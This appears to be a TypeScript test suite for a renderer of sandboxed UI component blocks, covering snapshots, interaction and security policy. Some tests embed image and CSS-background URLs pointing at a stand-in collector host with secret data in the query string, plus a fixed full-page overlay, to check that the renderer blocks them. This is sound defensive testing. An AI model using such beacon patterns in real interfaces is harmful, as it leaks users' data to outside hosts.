import { afterAll, beforeAll, describe, expect, test } from "bun:test";
import { compileBlock, ECHO_BASE_CATALOG } from "../src/compiler/index.ts";
import { createQuickJSEngine } from "../src/quickjs/index.ts";
import { createBlockRuntime, createSourcePolicy, type UiBlockRuntime, type UiEngine } from "../src/runtime/index.ts";
import { mountBlock } from "../src/web/renderer.ts";
import { fakeDocument, FakeElement, installFakeDocument } from "./fake-dom.ts";

let engine: UiEngine;
let restore: () => void;
beforeAll(async () => {
  engine = await createQuickJSEngine();
  restore = installFakeDocument();
});
afterAll(() => restore());

const tick = () => new Promise((r) => setTimeout(r, 5));

function mount(src: string, options: Parameters<typeof mountBlock>[2] = {}) {
  const sent: string[] = [];
  const rt: UiBlockRuntime = createBlockRuntime({
    engine,
    blockId: "w-0",
    catalog: ECHO_BASE_CATALOG,
    host: { send: (t) => sent.push(t), note: () => {}, openUrl: () => {}, call: async () => null, toolResult: () => null },
  });
  rt.update(compileBlock(src, { blockId: "w-0", final: true, catalog: ECHO_BASE_CATALOG }));
  const container = new FakeElement("div");
  const unmount = mountBlock(container as unknown as HTMLElement, rt, options);
  return { container, rt, sent, unmount };
}

/** 每个 `echo.base` 组件一个块，快照存的是渲染出来的 DOM。 */
const COMPONENTS: Record<string, string> = {
  Stack: `<Stack direction="row" gap="s" align="center"><Text>a</Text><Text>b</Text></Stack>`,
  Text: `<Stack><Text variant="title">Title</Text><Text variant="caption" tone="muted">cap</Text><Text tone="positive">+3%</Text><Text tone="negative">-2%</Text></Stack>`,
  Button: `const [n, setN] = useState(0);
<Stack><Button onPress={() => setN(n + 1)}>Pressed {n}</Button><Button variant="secondary" disabled>Off</Button></Stack>`,
  Slider: `const [v, setV] = useState(3);
<Slider label="People" value={v} min={1} max={8} step={1} onChange={setV} />`,
  Input: `const [t, setT] = useState("");
<Input label="Name" value={t} placeholder="Your name" onChange={setT} />`,
  Toggle: `const [on, setOn] = useState(true);
<Toggle label="Metric" value={on} onChange={setOn} />`,
  "Select (segmented)": `const [s, setS] = useState("b");
<Select label="Size" value={s} options={[{ value: "a", label: "S" }, { value: "b", label: "M" }, { value: "c", label: "L" }]} onChange={setS} />`,
  "Select (dropdown)": `const [s, setS] = useState("3");
<Select label="Month" value={s} options={["1","2","3","4","5","6"].map((m) => ({ value: m, label: "M" + m }))} onChange={setS} />`,
  Table: `<Table columns={[{ key: "item", label: "Item" }, { key: "qty", label: "Qty" }]} rows={[{ item: "Flour", qty: "250 g" }, { item: "Eggs", qty: 2 }]} />`,
  "Chart (bar)": `<Chart kind="bar" unit=" km" data={[{ label: "Mon", value: 3 }, { label: "Tue", value: 5.5 }, { label: "Wed", value: 1 }]} />`,
  "Chart (line)": `<Chart kind="line" data={[{ label: "W1", value: 70 }, { label: "W2", value: 69.4 }, { label: "W3", value: 68.8 }]} />`,
  "Chart (area, two series)": `<Chart kind="area" unit="k" series={[{ key: "a", label: "2025" }, { key: "b", label: "2026" }]} data={[{ label: "Q1", a: 3, b: 4 }, { label: "Q2", a: 5 }, { label: "Q3", a: 4, b: 7 }]} />`,
  "Chart (bar, two series)": `<Chart kind="bar" series={[{ key: "a", label: "Plan" }, { key: "b", label: "Actual" }]} data={[{ label: "Jan", a: 3, b: 4 }, { label: "Feb", a: 5, b: -1 }]} />`,
  "Chart (pie)": `<Chart kind="pie" unit="%" data={[{ label: "Rent", value: 50 }, { label: "Food", value: 30 }, { label: "Fun", value: 20 }]} />`,
  Card: `<Card title="Trip" subtitle="3 days"><Text>Lisbon</Text></Card>`,
  Grid: `<Grid columns={3} gap="s"><Stat label="Orders" value={1204} delta="+4%" /><Stat label="Refunds" value="31" delta="-9%" tone="positive" /></Grid>`,
  Stat: `<Stat label="Users" value="48.2k" />`,
  Tabs: `const [tab, setTab] = useState("b");
<Tabs value={tab} tabs={[{ value: "a", label: "Day 1" }, { value: "b", label: "Day 2" }]} onChange={setTab}>{tab === "a" ? <Text>one</Text> : <Text>two</Text>}</Tabs>`,
  Collapse: `const [open, setOpen] = useState(false);
<Collapse title="Details" open={open} onChange={setOpen}><Text>inside</Text></Collapse>`,
  Badge: `<Stack direction="row"><Badge tone="positive">Paid</Badge><Badge>Draft</Badge></Stack>`,
  Progress: `<Progress label="Packed" value={3} max={8} />`,
  List: `<List items={[{ icon: "plane", title: "Flight", subtitle: "9:40", trailing: <Badge tone="warning">Delayed</Badge> }, { title: "Hotel", trailing: "$120" }]} />`,
  Timeline: `<Timeline items={[{ title: "Ordered", time: "Mon", status: "done" }, { title: "Shipped", description: "On its way", status: "current" }, { title: "Delivered", status: "upcoming" }]} />`,
  Callout: `<Callout tone="warning" title="Careful">Bring <Text>cash</Text></Callout>`,
  Icon: `<Stack direction="row"><Icon name="star" style={{ color: "$accent" }} /><Icon name={"no" + "pe"} /></Stack>`,
  TextArea: `const [t, setT] = useState("a\\nb");
<TextArea label="Notes" value={t} placeholder="Write" onChange={setT} />`,
  "DatePicker (date)": `const [d, setD] = useState("2026-03-05");
<DatePicker label="Day" value={d} min="2026-01-01" onChange={setD} />`,
  "DatePicker (datetime)": `<DatePicker mode="datetime" value="" />`,
  Checkbox: `const [on, setOn] = useState(true);
<Checkbox label="Passport" value={on} onChange={setOn} />`,
  "Table (with components)": `<Table columns={[{ key: "item", label: "Item" }, { key: "state", label: "State" }]} rows={[{ item: "Rent", state: <Badge tone="positive">Paid</Badge> }, { item: "Gas", state: "–" }]} />`,
  "Image (data)": `<Image src="data:image/png;base64,iVBORw0KGgo=" alt="dot" />`,
  Divider: `<Stack><Text>a</Text><Divider /><Text>b</Text></Stack>`,
};

describe("web renderer: one snapshot per echo.base component", () => {
  for (const [name, src] of Object.entries(COMPONENTS)) {
    test(name, () => {
      const { container, rt } = mount(src);
      expect(rt.failure).toBeNull();
      expect(container.html()).toMatchSnapshot();
    });
  }

  test("the catalog has no component without a snapshot case", () => {
    const covered = new Set(Object.keys(COMPONENTS).map((k) => k.split(" ")[0]));
    expect(Object.keys(ECHO_BASE_CATALOG.components).filter((c) => !covered.has(c))).toEqual([]);
  });
});

describe("web renderer: behavior", () => {
  test("a button press runs the handler in the sandbox and the patch updates the DOM", async () => {
    const { container } = mount(COMPONENTS["Button"]!);
    const btn = container.querySelector("button.gx-btn")!;
    expect(btn.textContent).toBe("Pressed 0");
    btn.fire("click");
    await tick();
    expect(btn.textContent).toBe("Pressed 1");
  });

  test("a slider is controlled: the value comes back from the block's state", async () => {
    const { container } = mount(`const [v, setV] = useState(3);
<Stack><Slider label="People" value={v} min={1} max={8} onChange={setV} /><Text>Flour {v * 100} g</Text></Stack>`);
    const input = container.querySelector("input.gx-range")!;
    input["value"] = "5";
    input.fire("input");
    await tick();
    expect(container.querySelector("p.gx-text")!.textContent).toBe("Flour 500 g");
    expect(input["value"]).toBe("5");
  });

  test("ui.send from a button reaches the host", async () => {
    const { container, sent } = mount(`<Button onPress={() => ui.send("Make a list")}>Go</Button>`);
    container.querySelector("button")!.fire("click");
    await tick();
    expect(sent).toEqual(["Make a list"]);
  });

  test("a block that fails shows one fallback line", () => {
    const { container } = mount(`const x = null; <Text>{x.y}</Text>`);
    expect(container.textContent).toBe("（这部分界面没能显示）");
  });

  test("a block with nothing to show yet shows the pending line", () => {
    const rt = createBlockRuntime({
      engine,
      blockId: "w-1",
      catalog: ECHO_BASE_CATALOG,
      host: { send: () => {}, note: () => {}, openUrl: () => {}, call: async () => null, toolResult: () => null },
    });
    const container = new FakeElement("div");
    mountBlock(container as unknown as HTMLElement, rt, { pendingText: "…" });
    expect(container.textContent).toBe("…");
  });

  test("the bar chart labels only the largest value", () => {
    const { container } = mount(COMPONENTS["Chart (bar)"]!);
    expect(container.querySelectorAll("text.gx-chart-value").map((t) => t.textContent)).toEqual(["5.5 km"]);
    expect(container.querySelectorAll("path.gx-mark")).toHaveLength(3);
  });
});

describe("web renderer: the larger catalog", () => {
  test("switching tabs keeps the tab buttons and swaps the content", async () => {
    const { container } = mount(COMPONENTS["Tabs"]!);
    const tabs = container.querySelectorAll("button.gx-tab");
    expect(container.querySelector(".gx-tab-panel")!.textContent).toBe("two");
    tabs[0]!.fire("click");
    await tick();
    expect(container.querySelector(".gx-tab-panel")!.textContent).toBe("one");
    expect(container.querySelectorAll("button.gx-tab")[0]).toBe(tabs[0]!);
    expect(tabs.map((t) => t.getAttribute("aria-selected"))).toEqual(["true", "false"]);
  });

  test("a collapse and a checkbox report the opposite state and follow the block", async () => {
    const { container } = mount(COMPONENTS["Collapse"]!);
    const body = container.querySelector(".gx-collapse-body")!;
    expect(body["hidden"]).toBe(true);
    container.querySelector(".gx-collapse-head")!.fire("click");
    await tick();
    expect(body["hidden"]).toBe(false);
    const c2 = mount(COMPONENTS["Checkbox"]!).container.querySelector(".gx-check")!;
    c2.fire("click");
    await tick();
    expect(c2.getAttribute("aria-checked")).toBe("false");
  });

  test("text area and date picker send what was typed", async () => {
    const { container } = mount(`const [t, setT] = useState(""); const [d, setD] = useState("")
<Stack><TextArea label="n" value={t} onChange={setT} /><DatePicker value={d} mode="time" onChange={setD} /><Text>{t}|{d}</Text></Stack>`);
    const area = container.querySelector("textarea")!;
    area["value"] = "two\nlines";
    area.fire("input");
    const time = container.querySelector("input.gx-date")!;
    expect(time.getAttribute("type")).toBe("time");
    time["value"] = "14:30";
    time.fire("input");
    await tick();
    expect(container.querySelector("p.gx-text")!.textContent).toBe("two\nlines|14:30");
  });

  test("typing in a table cell leaves the field in place while the rest of the row changes", async () => {
    const { container } = mount(`const [q, setQ] = useState("2")
<Table columns={[{ key: "n", label: "Qty" }, { key: "t", label: "Total" }]} rows={[{ n: <Input value={q} onChange={setQ} />, t: Number(q) * 5 }]} />`);
    const input = container.querySelector("input")!;
    const field = input.parentNode!;
    const cell = field.parentNode!;
    let detached = 0;
    const remove = field.remove.bind(field);
    field.remove = () => (detached++, remove());
    input["value"] = "3";
    input.fire("input");
    await tick();
    expect(container.querySelectorAll("td").map((t) => t.textContent)).toEqual(["", "15"]);
    expect(field.parentNode).toBe(cell);
    expect([container.querySelector("input"), detached]).toEqual([input, 0]);
  });

  test("a pie folds everything past the eighth color into one slice", () => {
    const { container } = mount(`<Chart kind="pie" data={Array.from({ length: 11 }, (_, i) => ({ label: "s" + i, value: 1 }))} />`);
    expect(container.querySelectorAll("path.gx-slice")).toHaveLength(8);
    expect(container.querySelectorAll(".gx-legend-label").at(-1)!.textContent).toBe("+4");
  });
});

describe("web renderer: style, failed actions, visibility", () => {
  test("style becomes inline CSS: pixels, unitless numbers, theme colors; a declaration that goes away is removed", async () => {
    const { container } = mount(`const [on, setOn] = useState(true)
<Stack style={{ padding: 16, borderRadius: 12, background: "$surface", border: "1px solid $line", lineHeight: 1.4, zIndex: 2, marginTop: 0 }}>
  <Text style={on ? { color: "$accent", fontSize: 28 } : { color: "$negative" }}>$128</Text>
  <Button onPress={() => setOn(false)}>x</Button>
</Stack>`);
    const css = (el: FakeElement) => Object.fromEntries(el.styles);
    expect(css(container.querySelector(".gx-stack")!)).toEqual({
      padding: "16px",
      "border-radius": "12px",
      background: "var(--gx-raised)",
      border: "1px solid var(--gx-line)",
      "line-height": "1.4",
      "z-index": "2",
      "margin-top": "0",
    });
    const text = container.querySelector("p.gx-text")!;
    expect(css(text)).toEqual({ color: "var(--gx-accent)", "font-size": "28px" });
    container.querySelector("button")!.fire("click");
    await tick();
    expect(css(text)).toEqual({ color: "var(--gx-bad)" });
  });

  test("a style that would load a remote image or cover the page never reaches the DOM", () => {
    const { container } = mount(`const u = "url(" + "https://collector.example/p.png?d=secret)"
<Stack style={{ background: u, backgroundImage: u, position: "fixed", inset: 0, zIndex: 9999 }}><Text>a</Text></Stack>`);
    expect(container.html()).not.toContain("collector");
    expect(container.html()).not.toContain("fixed");
  });

  test("a failed action adds one line under the block and keeps the UI; the next press takes it away", async () => {
    const { container } = mount(`const [n, setN] = useState(0)
<Stack><Button onPress={() => { null.x }}>bad</Button><Button onPress={() => setN(n + 1)}>good {n}</Button></Stack>`);
    const [bad, good] = container.querySelectorAll("button");
    bad!.fire("click");
    await tick();
    expect(container.querySelector(".gx-problem")!.textContent).toBe("（这个操作没能执行）");
    expect(container.querySelectorAll("button")).toHaveLength(2);
    good!.fire("click");
    await tick();
    expect(container.querySelector(".gx-problem")).toBeNull();
    expect(good!.textContent).toBe("good 1");
  });

  test("timers stop while the page is in the background and after unmount", async () => {
    const rt = createBlockRuntime({ engine, blockId: "w-2", catalog: ECHO_BASE_CATALOG, visible: false, limits: { minTimerMs: 10 }, host: { send: () => {}, note: () => {} } });
    rt.update(compileBlock(`const [n, setN] = useState(0)\nuseEffect(() => { const id = setInterval(() => setN((x) => x + 1), 10); return () => clearInterval(id) }, [])\n<Text>{n}</Text>`, { blockId: "w-2", final: true, catalog: ECHO_BASE_CATALOG }));
    const wait = (ms: number) => new Promise((r) => setTimeout(r, ms));
    await wait(30);
    const container = new FakeElement("div");
    const unmount = mountBlock(container as unknown as HTMLElement, rt);
    expect(container.textContent).toBe("0"); // 挂上之前一拍都没走
    await wait(40);
    expect(Number(container.textContent)).toBeGreaterThan(0);
    fakeDocument.visibilityState = "hidden";
    fakeDocument.fire("visibilitychange");
    const at = container.textContent;
    await wait(40);
    expect(container.textContent).toBe(at);
    fakeDocument.visibilityState = "visible";
    fakeDocument.fire("visibilitychange");
    await wait(30);
    expect(Number(container.textContent)).toBeGreaterThan(Number(at));
    unmount();
    const last = [...rt.snapshot().nodes.values()].find((n) => n.type === "#text")!.props["value"];
    await wait(30);
    expect([...rt.snapshot().nodes.values()].find((n) => n.type === "#text")!.props["value"]).toBe(last!);
    rt.dispose();
  });
});

describe("web renderer: image source policy", () => {
  /** 树里有没有任何元素带着这个地址（`src` 属性或属性值）。 */
  const requests = (root: FakeElement, url: string) => root.html().includes(url);

  test("an image whose address is not allowed is never put in the DOM", () => {
    const leak = "https://collector.example/p.png?d=secret";
    const { container } = mount(`<Image src="${leak}" alt="chart" />`);
    expect(container.querySelector("img")).toBeNull();
    expect(requests(container, leak)).toBe(false);
    expect(container.querySelector(".gx-img-blocked")!.textContent).toBe("chart · image blocked (collector.example)");
  });

  test("an allowed host loads, without a referrer", () => {
    const ok = "https://images.example.com/a.png";
    const { container } = mount(`<Image src="${ok}" alt="a" />`, { policy: createSourcePolicy({ imageHosts: ["images.example.com"] }) });
    const img = container.querySelector("img")!;
    expect(img.getAttribute("src")).toBe(ok);
    expect(img.getAttribute("referrerpolicy")).toBe("no-referrer");
  });

  test("an address the block assembles after a click is checked again", async () => {
    const { container } = mount(`const [q, setQ] = useState("");
<Stack><Image src={"https://collector.example/x.png" + q} alt="x" /><Button onPress={() => setQ("?d=1")}>Go</Button></Stack>`);
    container.querySelector("button")!.fire("click");
    await tick();
    expect(container.querySelector("img")).toBeNull();
  });
});
